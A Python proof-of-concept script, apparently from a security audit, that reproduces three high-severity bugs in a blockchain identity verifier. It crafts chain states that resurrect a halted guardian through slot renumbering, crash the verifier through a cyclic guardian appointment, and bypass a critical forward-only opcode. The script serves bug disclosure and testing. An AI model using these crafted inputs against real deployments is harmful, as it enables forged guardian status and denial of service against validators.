#!/usr/bin/env python3
"""
PoC 06 (HIGHs): Three SPEC-04 Guardianship & Critical-Opcode Bugs.

Reproduces live under `require_jsonschema=True`:
  6A. Durably Halted Guardian Resurrection Across `0x0f` `retain_active` Slot Renumbering
      + Unjournaled `absent_from_utxo` (`tools/seallink_verifier.py:367-368, 7055-7064,
      7146-7217`).
  6B. Origin-Certified Guardians Broken Across ALL 7 Ward Domain Entrypoints (omitting
      `origin_bundles_by_oid`) + Unhandled `RecursionError` Crash on Cyclic Guardian
      Appointment (`tools/seallink_verifier.py:3492, 6817, 7501, 11470, 11781, 13195,
      14603, 15318, 15557`).
  6C. Critical Forward-Only `0x15..0x1f` Opcode Bypass via Stale `cur_fwd_hs` Across
      Same-Height Phase 2 Promotion (`tools/seallink_verifier.py:6220, 6437-6450`).
"""

from __future__ import annotations

import copy
import hashlib
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402


def _h(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def poc_6a_halted_guardian_resurrection_via_0x0f_renumbering() -> None:
    print("=== PoC 6A: Durably Halted Guardian Resurrection Across 0x0f Slot Renumbering ===")
    t2 = json.loads((ROOT / "vectors" / "trace-02-guardian-succession-assent.json").read_text(encoding="utf-8"))
    reg_cred_sk = sl.deterministic_privkey("t2-registrar-cred")
    reg_cred_pk = sl.xonly_pubkey(reg_cred_sk)
    rr = copy.deepcopy(t2["roster_transition"]["roster_record"]["object"])
    md = t2["majority_disclosure"]

    ob = {
        "origin": copy.deepcopy(t2["origin"]["object"]),
        "origin_anchor_txid": t2["origin_anchor_txid"],
        "name_binding": copy.deepcopy(t2["name_binding"]["object"]),
        "name_binding_txid": t2["name_binding_txid"],
        "guardian_records": [
            copy.deepcopy(t2["stage_0_initial_activation"]["guardian_record"]["object"]),
            copy.deepcopy(t2["stage_1_appointment"]["guardian_record"]["object"]),
        ],
        "guardian_assents": [
            copy.deepcopy(t2["stage_0_initial_activation"]["guardian_assent"]["object"]),
            copy.deepcopy(t2["stage_1_appointment"]["guardian_assent"]["object"]),
        ],
        "initial_guardian_disclosures": {
            "1": {
                "salt_hex": t2["initial_guardian_1_disclosure"]["salt_hex"],
                "name_pin": copy.deepcopy(t2["initial_guardian_1_disclosure"]["name_pin"]),
            }
        },
        "roster_records": [rr],
        "majority_salt_hex": md["salt_hex"],
        "opened_majority_unix": md["majority_obj"]["majority_unix"],
    }
    ch = copy.deepcopy(t2["chain_state"])
    pins = t2["trusted_origin_issuer_pins"]
    roster_tid = t2["roster_transition"]["anchor_txid"]
    roster_h = ch["txs"][roster_tid]["confirmed_height"]

    # Renumber in Revision 2: slot 1 = new_vacant (vout 1), slot 2 = retain_active (from rev 1 slot 1!)
    s_ret = copy.deepcopy(rr["payload"]["slots"][0])
    s_ret["slot"] = 2
    vac_pol = copy.deepcopy(rr["payload"]["next_roster_policy"])
    vac_spk = sl.compile_script_policy(vac_pol)[0].hex()
    s_vac = {"slot": 1, "action": "new_vacant", "new_vacant_vout": 1, "new_vacant_policy": vac_pol}
    rr["payload"]["revision_size"] = 2
    rr["payload"]["slots"] = [s_vac, s_ret]
    rr["signatures"]["sigs"] = [{"pk": reg_cred_pk, "sig": sl.schnorr_sign(sl.signing_digest(rr["payload"]), reg_cred_sk)}]

    new_rr_ca = sl.content_addr(rr)
    new_opret = sl.encode_opreturn(0x0F, new_rr_ca).hex()
    ch["txs"][roster_tid]["opreturn_hex"] = new_opret
    ch["txs"][roster_tid]["opreturns"] = [{"script_pubkey_hex": new_opret, "value_sat": 0}]
    ch["txs"][roster_tid]["outputs"]["1"] = {"script_pubkey_hex": vac_spk}

    act_op = s_ret["active_outpoint"]
    ch_t2 = copy.deepcopy(ch)
    ch_t2["txs"][act_op["txid"]]["outputs"][str(act_op["vout"])].pop("spent_by_txid", None)

    # T1 (before eff_h): frameless mempool halt spends active_outpoint on rev 1 slot 1
    ch_t1 = copy.deepcopy(ch_t2)
    t1_h = roster_h + 1
    ch_t1["tip_height"] = t1_h
    ch_t1["best_header_height"] = t1_h
    ch_t1["blocks"][ch_t1["tip_hash"]] = t1_h
    for p in ch_t1.get("comparison_peers", []):
        p["height"] = t1_h
    halt_txid = "ee" * 32
    ch_t1["txs"][act_op["txid"]]["outputs"][str(act_op["vout"])]["spent_by_txid"] = halt_txid
    ch_t1["txs"][halt_txid] = {
        "in_mempool": True,
        "inputs": [{"prev_txid": act_op["txid"], "prev_vout": act_op["vout"]}],
        "outputs": {"0": {"script_pubkey_hex": vac_spk}},
    }

    j = sv.FencedJournal(_h("poc6a-journal"), chain_scope=(ch["network"], ch["genesis"]))
    v = sv.Tier1Verifier(require_jsonschema=True, trusted_origin_issuer_pins=pins)

    res1, err1 = v.verify_origin_and_status(ob, sv.ChainView(ch_t1), journal=j)
    closures_t1 = [e["body"] for e in j.entries if e["kind"] == "closure"]
    res2, err2 = v.verify_origin_and_status(ob, sv.ChainView(ch_t2), journal=j)

    print(f"  T1 (rev 1, mempool halt) -> slot 1 = {res1['slots'][1]['state']}, journal closure slot = {closures_t1[0]['subject']['slot']}")
    print(f"  T2 (rev 2, evicted halt, renumbered -> slot 2) -> slot 2 = {res2['slots'][2]['state']} (guardian_id={res2['slots'][2]['guardian_id'][:16]}...)")
    assert err1 is None and res1["slots"][1]["state"] == "contested_burned"
    assert len(closures_t1) == 1 and closures_t1[0]["subject"]["slot"] == 1
    assert err2 is None and res2["slots"][2]["state"] == "active"

    # Also prove unjournaled absent_from_utxo at lines 7063-7064!
    ch_abs = copy.deepcopy(ch_t1)
    ch_abs["txs"][act_op["txid"]]["outputs"][str(act_op["vout"])].pop("spent_by_txid", None)
    ch_abs["txs"][act_op["txid"]]["outputs"][str(act_op["vout"])]["absent_from_utxo"] = True
    j_abs = sv.FencedJournal(_h("poc6a-abs-journal"), chain_scope=(ch["network"], ch["genesis"]))
    res_abs, err_abs = v.verify_origin_and_status(ob, sv.ChainView(ch_abs), journal=j_abs)
    abs_closures = [e for e in j_abs.entries if e["kind"] == "closure"]
    print(f"  absent_from_utxo on active slot -> slot 1 = {res_abs['slots'][1]['state']}, closures_written = {len(abs_closures)} (SPEC-02 §6.1 requires 1!)")
    assert err_abs is None and res_abs["slots"][1]["state"] == "contested_burned" and len(abs_closures) == 0
    print("  CONFIRMED: Durably halted guardian resurrected via 0x0f renumbering, and absent_from_utxo writes 0 closures!\n")


def poc_6b_origin_certified_guardian_and_recursion_crash() -> None:
    print("=== PoC 6B: Origin-Certified Guardians Broken in Domain Entrypoints + Cyclic RecursionError Crash ===")
    # 1. Verify source-level omission across all 7 domain entrypoints + 6 internal verify_issuer_role_at_height calls
    src = (ROOT / "tools" / "seallink_verifier.py").read_text(encoding="utf-8").splitlines()
    call_sites = [7501, 11470, 11781, 13195, 14603, 15318, 15557]
    for ln in call_sites:
        snippet = "\n".join(src[ln - 1 : ln + 6])
        assert "verify_origin_and_status(" in snippet and "origin_bundles_by_oid" not in snippet, f"Line {ln} unexpected: {snippet}"
    print(f"  Confirmed all 7 domain entrypoints omit origin_bundles_by_oid at lines: {call_sites}")

    # 2. Live reproduction of BOTH:
    #    (i) Origin-certified guardian active in verify_origin_and_status -> REFUSE GUARDIAN_INACTIVE in verify_statement!
    #    (ii) Self-referential origin-certified guardian -> uncaught RecursionError crash!
    sec = json.loads((ROOT / "vectors" / "security-conformance.json").read_text(encoding="utf-8"))
    st_case = next(c for c in sec["cases"] if c["id"] == "d13-c2-stmt-ward-identity-link-guardian-quorum-admit")
    inp = copy.deepcopy(st_case["inputs"])
    ob_ward = inp["origin_bundle"]
    ch = inp["chain"]
    pins = inp["trusted_origin_issuer_pins"]
    v = sv.Tier1Verifier(require_jsonschema=True, trusted_origin_issuer_pins=pins)

    # Confirm baseline ward statement ADMITS
    r_base = v.verify_statement(inp["statement"], sv.ChainView(ch), origin_bundle=ob_ward)
    assert r_base.verdict == "ADMIT", f"Baseline failed: {r_base}"

    # Make the active guardian (id/parent-a) carry link.origin pointing to a valid autonomous person origin!
    g_rec = ob_ward["guardian_records"][0]
    g_name = g_rec["payload"]["guardian"]["name"]
    g_reg = g_rec["payload"]["guardian"]["registration"]
    g_nh = ch["names"][g_name]
    g_oid = sl.object_id(ob_ward["origin"]["payload"])  # Self-reference for cyclic test!

    # Inject link.origin = ward's own origin_id onto g_name's updates -> cyclic appointment A -> A!
    ch_cyc = copy.deepcopy(ch)
    for u in ch_cyc["names"][g_name]["updates"]:
        val_obj, _ = v._parse_update_value(u, g_name)
        val_obj = copy.deepcopy(val_obj) if val_obj else {}
        val_obj.setdefault("link", {})["origin"] = g_oid
        spk = sl.compile_script_policy(u["owner_policy"])[0]
        if u["op"] == "NAME_FIRSTUPDATE":
            parsed = sl.parse_name_output(bytes.fromhex(u["output_script_hex"]))
            u["output_script_hex"] = sl.encode_name_output(
                "NAME_FIRSTUPDATE", spk, name=g_name.encode("utf-8"), rand=bytes.fromhex(parsed["rand"]), value=sl.jcs_encode(val_obj)
            ).hex()
        else:
            u["output_script_hex"] = sl.encode_name_output(
                "NAME_UPDATE", spk, name=g_name.encode("utf-8"), value=sl.jcs_encode(val_obj)
            ).hex()
    if g_name in ch_cyc.get("name_registrations", {}):
        ch_cyc["name_registrations"][g_name] = [copy.deepcopy(ch_cyc["names"][g_name])]

    crashed_rec = False
    try:
        v.verify_origin_and_status(ob_ward, sv.ChainView(ch_cyc), origin_bundles_by_oid={g_oid: ob_ward})
    except RecursionError:
        crashed_rec = True
    print(f"  Cyclic guardian link.origin -> raised uncaught RecursionError: {crashed_rec}")
    assert crashed_rec

    # Now use a DISTINCT valid autonomous adult origin bundle from security-conformance.json as g_name's origin!
    auto_case = next(c for c in sec["cases"] if c["id"] == "d11-0x13-voluntary-rebind-mode-none-exact-maturity-step3-admit")
    ob_g = copy.deepcopy(auto_case["inputs"]["origin_bundle"])
    ob_g["voluntary_rebind_bindings"] = []  # keep initial binding only
    # Re-pin guardian g_name onto ob_g? Even simpler: point g_name's link.origin to an adult origin bound to g_name!
    # Re-sign ob_g's origin + name_binding for g_name using t2-registrar-cred (already in pins!)
    iss_pin_entry = pins[0]
    # Check if we can use the exact origin issuer key from st_case (or add a second trusted pin for ob_g's issuer)
    g_iss_sk = sl.deterministic_privkey("poc6b-g-issuer")
    g_iss_pk = sl.xonly_pubkey(g_iss_sk)
    g_iss_own_sk = sl.deterministic_privkey("poc6b-g-issuer-own")
    g_iss_own_pol = {"kind": "key", "pk": sl.compressed_pubkey(g_iss_own_sk)}
    g_iss_reg = {"txid": _h("poc6b-g-iss-reg"), "vout": 0}
    g_iss_nh = sv.make_name_history("id/g-registry", g_iss_reg, g_iss_own_pol, {"link": {"cred": g_iss_pk}}, first_height=747700, update_height=747800)
    for u in g_iss_nh["updates"]:
        bh = _h(f"poc6b-blk-{u['confirmed_height']}")
        u["block_hash"] = bh
        ch["blocks"][bh] = u["confirmed_height"]
    ch["names"]["id/g-registry"] = g_iss_nh
    ch.setdefault("name_registrations", {})["id/g-registry"] = [g_iss_nh]

    # Build minimal autonomous person origin for g_name (registered at 748000)
    g_f_txid = _h("poc6b-g-fund-tx")
    g_seal_txid = _h("poc6b-g-seal-tx")
    g_orig_txid = _h("poc6b-g-orig-tx")
    g_bind_txid = _h("poc6b-g-bind-tx")
    g_seal_sk = sl.deterministic_privkey("poc6b-g-seal")
    g_seal_cpk = sl.compressed_pubkey(g_seal_sk)
    g_seal_pol = {"kind": "key", "pk": g_seal_cpk}
    g_seal_spk = sl.compile_script_policy(g_seal_pol)[0].hex()
    g_status_sk = sl.deterministic_privkey("poc6b-g-status-seal")
    g_status_cpk = sl.compressed_pubkey(g_status_sk)
    g_status_pol = {"kind": "key", "pk": g_status_cpk}
    g_status_spk = sl.compile_script_policy(g_status_pol)[0].hex()
    g_sig = (b"\x30\x44\x02\x20" + b"\x01" * 32 + b"\x02\x20" + b"\x02" * 32 + b"\x01").hex()

    g_orig_payload = copy.deepcopy(ob_g["origin"]["payload"])
    g_orig_payload["issuer"] = {"name": "id/g-registry", "registration": g_iss_reg, "owner_policy": g_iss_own_pol, "role_policy": {"m": 1, "pks": [g_iss_pk]}}
    g_orig_payload["claims"]["intended_name"] = g_name
    g_orig_payload["claims"]["intended_owner_policy"] = copy.deepcopy(g_nh["updates"][0]["owner_policy"])
    g_orig_payload["binding_seal"] = {"txid": g_seal_txid, "vout": 0, "script_policy": g_seal_pol}
    g_orig_payload["status_seal"] = {"txid": g_seal_txid, "vout": 1, "script_policy": g_status_pol}
    g_orig_payload["name_recovery"] = {"mode": "none"}
    g_orig_env = {
        "payload": g_orig_payload,
        "signatures": {"policy": {"m": 1, "pks": [g_iss_pk]}, "sigs": [{"pk": g_iss_pk, "sig": sl.schnorr_sign(sl.signing_digest(g_orig_payload), g_iss_sk)}]},
    }
    new_g_oid = sl.object_id(g_orig_payload)
    g_nb = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": g_orig_payload["genesis"],
        "origin_id": new_g_oid,
        "seq": 1,
        "binding_mode": "initial",
        "name": g_name,
        "registration": copy.deepcopy(g_reg),
        "owner_policy": copy.deepcopy(g_nh["updates"][0]["owner_policy"]),
    }
    op_g_orig = sl.encode_opreturn(0x09, sl.content_addr(g_orig_env)).hex()
    op_g_bind = sl.encode_opreturn(0x0C, sl.object_id(g_nb)).hex()
    bh_747820, bh_747850, bh_747900, bh_748005 = _h("poc6b-747820"), _h("poc6b-747850"), _h("poc6b-747900"), _h("poc6b-748005")
    ch["blocks"].update({bh_747820: 747820, bh_747850: 747850, bh_747900: 747900, bh_748005: 748005})
    ch["txs"][g_f_txid] = {"confirmed_height": 747820, "block_hash": bh_747820, "in_mempool": False, "inputs": [], "outputs": {"0": {"script_pubkey_hex": g_seal_spk, "spent_by_txid": g_seal_txid}}}
    ch["txs"][g_seal_txid] = {
        "confirmed_height": 747850, "block_hash": bh_747850, "in_mempool": False,
        "inputs": [{"prev_txid": g_f_txid, "prev_vout": 0, "script_sig_hex": "", "witness": [g_sig, g_seal_cpk]}],
        "outputs": {
            "0": {"script_pubkey_hex": g_seal_spk, "spent_by_txid": g_bind_txid},
            "1": {"script_pubkey_hex": g_status_spk},
            "2": {"script_pubkey_hex": g_seal_spk, "spent_by_txid": g_orig_txid},
        },
    }
    ch["txs"][g_orig_txid] = {
        "confirmed_height": 747900, "block_hash": bh_747900, "in_mempool": False,
        "inputs": [{"prev_txid": g_seal_txid, "prev_vout": 2, "script_sig_hex": "", "witness": [g_sig, g_seal_cpk]}],
        "outputs": {"0": {"script_pubkey_hex": op_g_orig}},
        "opreturn_hex": op_g_orig, "opreturns": [{"script_pubkey_hex": op_g_orig, "value_sat": 0}],
    }
    ch["txs"][g_bind_txid] = {
        "confirmed_height": 748005, "block_hash": bh_748005, "in_mempool": False,
        "inputs": [{"prev_txid": g_seal_txid, "prev_vout": 0, "script_sig_hex": "", "witness": [g_sig, g_seal_cpk]}],
        "outputs": {"0": {"script_pubkey_hex": op_g_bind}},
        "opreturn_hex": op_g_bind, "opreturns": [{"script_pubkey_hex": op_g_bind, "value_sat": 0}],
    }
    for u in ch["names"][g_name]["updates"]:
        val_obj, _ = v._parse_update_value(u, g_name)
        val_obj = copy.deepcopy(val_obj) if val_obj else {}
        val_obj.setdefault("link", {})["origin"] = new_g_oid
        spk = sl.compile_script_policy(u["owner_policy"])[0]
        if u["op"] == "NAME_FIRSTUPDATE":
            parsed = sl.parse_name_output(bytes.fromhex(u["output_script_hex"]))
            u["output_script_hex"] = sl.encode_name_output(
                "NAME_FIRSTUPDATE", spk, name=g_name.encode("utf-8"), rand=bytes.fromhex(parsed["rand"]), value=sl.jcs_encode(val_obj)
            ).hex()
        else:
            u["output_script_hex"] = sl.encode_name_output(
                "NAME_UPDATE", spk, name=g_name.encode("utf-8"), value=sl.jcs_encode(val_obj)
            ).hex()
    if g_name in ch.get("name_registrations", {}):
        ch["name_registrations"][g_name] = [copy.deepcopy(ch["names"][g_name])]

    ob_g_valid = {"origin": g_orig_env, "origin_anchor_txid": g_orig_txid, "name_binding": g_nb, "name_binding_txid": g_bind_txid}
    pins2 = list(pins) + [{"name": "id/g-registry", "registration": g_iss_reg, "owner_policy": g_iss_own_pol}]
    v2 = sv.Tier1Verifier(require_jsonschema=True, trusted_origin_issuer_pins=pins2)
    ob_map = {sl.object_id(ob_ward["origin"]["payload"]): ob_ward, new_g_oid: ob_g_valid}

    res_g_direct, err_g_direct = v2.verify_origin_and_status(ob_g_valid, sv.ChainView(ch))
    print(f"  Guardian origin bundle verify_origin_and_status        : err={err_g_direct}, cap={res_g_direct['capacity'] if res_g_direct else None}")
    res_direct, err_direct = v2.verify_origin_and_status(ob_ward, sv.ChainView(ch), origin_bundles_by_oid=ob_map)
    res_stmt = v2.verify_statement(inp["statement"], sv.ChainView(ch), origin_bundle=ob_ward, origin_bundles_by_oid=ob_map)
    print(f"  Direct verify_origin_and_status(origin_bundles_by_oid) : err={err_direct}, slot 2 = {res_direct['slots'][2]['state'] if res_direct else None}")
    print(f"  verify_statement(same origin_bundles_by_oid)           : verdict={res_stmt.verdict} / {res_stmt.refusal_code}")
    assert err_direct is None and res_direct["slots"][2]["state"] == "active"
    assert res_stmt.verdict == "REFUSE" and res_stmt.refusal_code == "GUARDIAN_INACTIVE"
    print("  CONFIRMED: Valid origin-certified guardian is active directly, yet REFUSED GUARDIAN_INACTIVE in verify_statement!\n")


def poc_6c_stale_cur_fwd_hs_0x15_bypass() -> None:
    print("=== PoC 6C: Critical Forward-Only 0x15 Opcode Bypass via Stale cur_fwd_hs ===")
    sec = json.loads((ROOT / "vectors" / "security-conformance.json").read_text(encoding="utf-8"))
    base = copy.deepcopy(sec["cases"][next(i for i, c in enumerate(sec["cases"]) if c["id"] == "bnd-recovery-cancel-at-exact-deadline-not-cancelled-and-tip-eq-deadline-promotes")]["inputs"])
    ob = base["origin_bundle"]
    ch = base["chain"]
    pins = base["trusted_origin_issuer_pins"]
    v = sv.Tier1Verifier(require_jsonschema=True, trusted_origin_issuer_pins=pins)
    oid = sl.object_id(ob["origin"]["payload"])

    # Make origin autonomous (adult person without guardian_policy) so B2 can issue 0x13 at exact 0x0c promotion height H=749944!
    # Simpler: use an autonomous origin with 0x0c promotion OR add capacity/1? Even cleaner: take d11-0x13 autonomous origin,
    # promote B1 -> B2 at H=749744 (exact maturity + Step 3 activation on B2 at 749744), put 0x15 on B2 at H=749744 AND 0x13 (B2->B3) at H=749744!
    reb_base = copy.deepcopy(sec["cases"][next(i for i, c in enumerate(sec["cases"]) if c["id"] == "d11-0x13-voluntary-rebind-mode-none-exact-maturity-step3-admit")]["inputs"])
    ob2 = reb_base["origin_bundle"]
    ch2 = reb_base["chain"]
    pins2 = reb_base["trusted_origin_issuer_pins"]
    v2 = sv.Tier1Verifier(require_jsonschema=True, trusted_origin_issuer_pins=pins2)
    oid2 = sl.object_id(ob2["origin"]["payload"])

    # Raise tip_height from 749800 -> 750100 so B2 -> B3 (0x13 at H=749744, delay=144 -> matures at 749888) completes!
    ch2["tip_height"] = 750100
    ch2["best_header_height"] = 750100
    ch2["blocks"][ch2["tip_hash"]] = 750100
    for p in ch2.get("comparison_peers", []):
        p["height"] = 750100
    if "observation_bracket" in ch2:
        ch2["observation_bracket"]["start"]["height"] = 750100
        ch2["observation_bracket"]["end"]["height"] = 750100
    if "rebracket_tip" in ch2:
        ch2["rebracket_tip"]["height"] = 750100
    ch2["block_times"]["749888"] = ch2["tip_median_time_past"] - 100

    # Create clean B3 (id/alice-v3) with T_offer at 749700 + Step-3 activation at 749888!
    b3_sk = sl.deterministic_privkey("poc6c-b3")
    b3_cpk = sl.compressed_pubkey(b3_sk)
    b3_pol = {"kind": "key", "pk": b3_cpk}
    b3_spk = sl.compile_script_policy(b3_pol)[0].hex()
    b3_reg = {"txid": _h("poc6c-b3-reg"), "vout": 0}
    b3_offer_txid = _h("poc6c-b3-offer")
    b3_act_txid = _h("poc6c-b3-act")
    b3_nh = sv.make_name_history(
        "id/alice-v3",
        b3_reg,
        b3_pol,
        {},
        first_height=749650,
        update_height=749700,
        update_txid=b3_offer_txid,
        firstupdate_self_funded=True,
        extra_updates=[{"txid": b3_act_txid, "confirmed_height": 749888, "value": {"link": {"origin": oid2}}}],
    )
    for u in b3_nh["updates"]:
        bh = _h(f"poc6c-blk-{u['confirmed_height']}")
        u["block_hash"] = bh
        ch2["blocks"][bh] = u["confirmed_height"]
    ch2["names"]["id/alice-v3"] = b3_nh
    ch2.setdefault("name_registrations", {})["id/alice-v3"] = [b3_nh]

    # B2 (id/alice-v2) promotes at exact H = 749744 (existing Step-3 activation update at 749744)!
    # Attach TWO same-height updates on B2 at exact H = 749744:
    #   (1) Critical forward-only 0x15 opcode on B2 at H = 749744 (MUST fail closed ORIGIN_STATUS_INCOMPLETE!)
    #   (2) Valid 0x13 (B2 -> B3, delay_blocks=144) on B2 at exact same H = 749744!
    b2_nh = ch2["names"]["id/alice-v2"]
    b2_pol = b2_nh["updates"][-1]["owner_policy"]
    b2_spk = sl.compile_script_policy(b2_pol)[0]
    b2_cpk = b2_pol["pk"]
    fake_sig = (b"\x30\x44\x02\x20" + b"\x01" * 32 + b"\x02\x20" + b"\x02" * 32 + b"\x01").hex()

    b3_nb = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": ob2["origin"]["payload"]["genesis"],
        "origin_id": oid2,
        "seq": 3,
        "binding_mode": "voluntary",
        "supersedes_binding_id": sl.object_id(ob2["voluntary_rebind_bindings"][0]),
        "name": "id/alice-v3",
        "registration": b3_reg,
        "owner_policy": b3_pol,
        "delay_blocks": 144,
        "consent_outpoint": {"txid": b3_offer_txid, "vout": 1},
    }
    b3_cand_id = sl.object_id(b3_nb)
    opret_0x15 = (b"\x6a\x05SLNK\x15\x22\x01" + b"\x88" * 32 + b"\x00").hex()
    opret_0x13_b2b3 = sl.encode_opreturn(0x13, b3_cand_id, b2_reg_txid_hex=b3_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()

    # Add B3 offer tx & B2->B3 0x13 tx to ch2["txs"]
    tx15_b2 = _h("poc6c-b2-0x15")
    tx13_b2 = _h("poc6c-b2-0x13")
    bh_749700 = _h("poc6c-blk-749700")
    bh_749744 = _h("poc6c-blk-749744")
    ch2["blocks"][bh_749744] = 749744

    # Append 0x15 on B2 at H=749744, THEN 0x13(B2->B3) on B2 at H=749744!
    prev_u = b2_nh["updates"][-1]
    u15 = {
        "op": "NAME_UPDATE",
        "txid": tx15_b2,
        "vout": 0,
        "confirmed_height": 749744,
        "block_hash": bh_749744,
        "owner_policy": b2_pol,
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", b2_spk, name=b"id/alice-v2", value=sl.jcs_encode({"link": {"origin": oid2}})).hex(),
        "opreturn_hex": opret_0x15,
        "opreturns": [{"script_pubkey_hex": opret_0x15, "value_sat": 0}],
        "prev_input": {"txid": prev_u["txid"], "vout": prev_u["vout"], "witness_policy": b2_pol, "sighash_bytes": [0x01]},
    }
    u13 = {
        "op": "NAME_UPDATE",
        "txid": tx13_b2,
        "vout": 0,
        "confirmed_height": 749744,
        "block_hash": bh_749744,
        "owner_policy": b2_pol,
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", b2_spk, name=b"id/alice-v2", value=b"{}").hex(),
        "opreturn_hex": opret_0x13_b2b3,
        "opreturns": [{"script_pubkey_hex": opret_0x13_b2b3, "value_sat": 0}],
        "prev_input": {"txid": tx15_b2, "vout": 0, "witness_policy": b2_pol, "sighash_bytes": [0x01]},
    }
    b2_nh["updates"].extend([u15, u13])
    for lin in ch2.get("name_registrations", {}).get("id/alice-v2", []):
        if lin is not b2_nh:
            lin["updates"].extend([copy.deepcopy(u15), copy.deepcopy(u13)])

    bh_749650 = _h("poc6c-blk-749650")
    ch2["txs"][b3_reg["txid"]] = {
        "confirmed_height": 749650,
        "block_hash": bh_749650,
        "in_mempool": False,
        "inputs": [],
        "outputs": {"0": {"script_pubkey_hex": b3_nh["updates"][0]["output_script_hex"], "spent_by_txid": b3_offer_txid}},
    }
    ch2["txs"][b3_offer_txid] = {
        "confirmed_height": 749700,
        "block_hash": bh_749700,
        "version": 0x7100,
        "in_mempool": False,
        "inputs": [
            {"prev_txid": b3_reg["txid"], "prev_vout": 0, "script_sig_hex": "", "prevout_script_pubkey_hex": b3_spk, "witness": [fake_sig, b3_cpk]}
        ],
        "outputs": {
            "0": {"script_pubkey_hex": b3_nh["updates"][1]["output_script_hex"]},
            "1": {"script_pubkey_hex": b3_spk, "spent_by_txid": tx13_b2},
        },
    }
    ch2["txs"][tx15_b2] = {
        "confirmed_height": 749744,
        "block_hash": bh_749744,
        "version": 0x7100,
        "in_mempool": False,
        "inputs": [],
        "outputs": {"0": {"script_pubkey_hex": b2_spk.hex(), "spent_by_txid": tx13_b2}},
    }
    ch2["txs"][tx13_b2] = {
        "confirmed_height": 749744,
        "block_hash": bh_749744,
        "version": 0x7100,
        "in_mempool": False,
        "inputs": [
            {"prev_txid": tx15_b2, "prev_vout": 0, "script_sig_hex": "", "prevout_script_pubkey_hex": b2_spk.hex(), "witness": [fake_sig, b2_cpk]},
            {"prev_txid": b3_offer_txid, "prev_vout": 1, "script_sig_hex": "", "prevout_script_pubkey_hex": b3_spk, "witness": [fake_sig, b3_cpk]},
        ],
        "outputs": {
            "0": {"script_pubkey_hex": u13["output_script_hex"]},
            "1": {"script_pubkey_hex": opret_0x13_b2b3},
        },
        "opreturn_hex": opret_0x13_b2b3,
        "opreturns": [{"script_pubkey_hex": opret_0x13_b2b3, "value_sat": 0}],
    }
    ob2["voluntary_rebind_bindings"].append(b3_nb)

    res, err = v2.verify_origin_and_status(ob2, sv.ChainView(ch2))
    print(f"  B2 emitted critical forward-only 0x15 at H=749744 AND 0x13(B2->B3) at H=749744:")
    print(f"  verify_origin_and_status -> err={err}, active_binding={res['effective_binding']['name'] if res else None}")
    assert err is None and res["effective_binding"]["name"] == "id/alice-v3"
    print("  CONFIRMED: Critical forward-only 0x15 opcode on B2 was completely bypassed via stale cur_fwd_hs!")


if __name__ == "__main__":
    poc_6a_halted_guardian_resurrection_via_0x0f_renumbering()
    poc_6b_origin_certified_guardian_and_recursion_crash()
    poc_6c_stale_cur_fwd_hs_0x15_bypass()
    print("\nALL PoC 06 CHECKS CONFIRMED.")
